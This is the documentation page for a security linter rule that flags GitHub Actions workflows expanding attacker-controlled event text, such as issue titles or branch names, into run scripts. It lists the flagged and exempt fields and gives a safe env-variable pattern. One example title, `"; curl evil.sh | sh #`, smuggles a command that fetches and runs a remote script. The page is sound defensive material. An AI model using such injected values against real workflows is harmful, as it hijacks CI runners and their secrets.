---
id: github-actions-script-injection
title: github-actions-script-injection
description: "A workflow script expands attacker-controlled event text such as an issue title or branch name."
checker: security
group: "Rules"
impact: high
fixable: manual
---

## What it flags

A `${{ }}` expression in a step's `run:` script, or in the `script` input of `actions/github-script`, that reads event text its author controls: issue, pull request and discussion titles and bodies, comment and review bodies, commit messages and author and committer names and emails, wiki page names, branch names (`github.head_ref`, `github.event.pull_request.head.ref`, `github.event.workflow_run.head_branch`), and the fork's repository description and default branch (`head.repo.description`, `head.repo.default_branch`, and the same fields of `workflow_run.head_repository`). Field names are matched without regard to case and in bracket form (`github.event.issue['title']`), and `toJSON(github.event)`, `toJSON(github.event.issue)` or `toJSON(github.event.pull_request.head.repo)` counts because it serializes those fields. `${{ env.NAME }}` counts too when the step, job or workflow `env:` sets `NAME` from such a field; a narrower `env:` that sets it to a fixed value shadows it. The runner substitutes the text into the script before the shell runs it, so a title such as `"; curl evil.sh | sh #` becomes a command. Workflows in `.github/workflows/` and composite actions (`action.yml`) are checked. [GitHub docs](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections)

Not flagged: the same expression under `env:` or a `with:` input other than `script`, the shell variable (`$TITLE`) read at run time, a field used only inside `contains`, `startsWith` or `endsWith`, or compared with `==`, `!=`, `<` or `>` (the expression expands to `true` or `false`), and trusted contexts such as `github.sha` or `github.event.issue.number`. A script given as a YAML alias (`run: *script`) is checked and reported at the alias. Other aliases, such as an aliased `env:` value, are not expanded. Input names such as `Script` or `Ref` match in any letter case.

```yaml
- env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "$TITLE"
```

## Configuration

Set the rule to `"off"` in `loadwise.config.json` to drop its findings:

```json
{
  "rules": { "github-actions-script-injection": "off" }
}
```
